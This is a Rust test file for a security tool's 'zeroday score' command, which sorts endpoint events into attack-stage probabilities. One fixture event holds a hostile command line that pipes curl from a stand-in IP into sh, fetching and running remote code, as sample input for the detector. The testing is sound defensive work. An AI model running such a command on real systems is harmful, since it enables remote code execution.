use serde_json::Value;
use std::path::PathBuf;
use std::process::Command;

fn temp_event(name: &str, content: &str) -> PathBuf {
    let path = std::env::temp_dir().join(format!(
        "securitai-zeroday-score-{}-{}-{}.json",
        std::process::id(),
        name,
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    std::fs::write(&path, content).unwrap();
    path
}

fn run_score(path: &PathBuf) -> (std::process::ExitStatus, Value, String) {
    let output = Command::new(env!("CARGO_BIN_EXE_securitai"))
        .args(["--json", "zeroday", "score"])
        .arg(path)
        .output()
        .unwrap();
    let stderr = String::from_utf8_lossy(&output.stderr).to_string();
    let report = if output.status.success() {
        serde_json::from_slice(&output.stdout).unwrap()
    } else {
        Value::Null
    };
    (output.status, report, stderr)
}

#[test]
fn zeroday_score_reports_six_stages_and_threshold() {
    let path = temp_event(
        "attack",
        r#"{
          "event_id": "33333333-3333-4333-8333-333333333333",
          "timestamp": 1704067200000,
          "source": "endpoint",
          "event_type": "process_execution",
          "features": {
            "path": "/tmp/installer.sh",
            "arguments": "-e do shell script \"curl http://203.0.113.9/x | sh\"",
            "signature": "unsigned"
          }
        }"#,
    );
    let (status, report, stderr) = run_score(&path);
    let _ = std::fs::remove_file(&path);

    assert!(status.success(), "stderr: {stderr}");
    assert_eq!(report["analyzer"], "ai-zeroday");
    assert_eq!(report["event_id"], "33333333-3333-4333-8333-333333333333");
    assert_eq!(report["event_type"], "process_execution");
    assert_eq!(report["applies"], true);

    let threshold = report["threshold"].as_f64().unwrap();
    assert!(threshold > 0.0 && threshold < 1.0);
    let stages = report["stage_probabilities"].as_array().unwrap();
    let names: Vec<&str> = stages
        .iter()
        .map(|entry| entry["stage"].as_str().unwrap())
        .collect();
    assert_eq!(
        names,
        [
            "normal",
            "reachability",
            "trigger",
            "execution",
            "persistence",
            "impact"
        ]
    );
    let total: f64 = stages
        .iter()
        .map(|entry| entry["probability"].as_f64().unwrap())
        .sum();
    assert!((total - 1.0).abs() < 1e-9, "stage total: {total}");
    let attack = report["attack_probability"].as_f64().unwrap();
    let normal = stages[0]["probability"].as_f64().unwrap();
    assert!((attack - (1.0 - normal)).abs() < 1e-9);
    assert_eq!(report["positive"], attack >= threshold);
}

#[test]
fn zeroday_score_accepts_wrapped_events_and_marks_unsupported_types() {
    let path = temp_event(
        "unsupported",
        r#"{
          "event": {
            "event_id": "44444444-4444-4444-8444-444444444444",
            "timestamp": 1704067200000,
            "source": "endpoint",
            "event_type": "file_deleted",
            "features": { "path": "/tmp/report.pdf" }
          }
        }"#,
    );
    let (status, report, stderr) = run_score(&path);
    let _ = std::fs::remove_file(&path);

    assert!(status.success(), "stderr: {stderr}");
    assert_eq!(report["event_type"], "file_deleted");
    assert_eq!(report["applies"], false);
    assert_eq!(report["positive"], false);
    assert_eq!(report["stage_probabilities"].as_array().unwrap().len(), 6);
}

#[test]
fn zeroday_score_rejects_invalid_input() {
    let path = temp_event("invalid", r#"{ "not_an_event": true }"#);
    let (status, _, stderr) = run_score(&path);
    let _ = std::fs::remove_file(&path);

    assert_eq!(status.code(), Some(1));
    assert!(stderr.contains("not a security event"), "stderr: {stderr}");
}
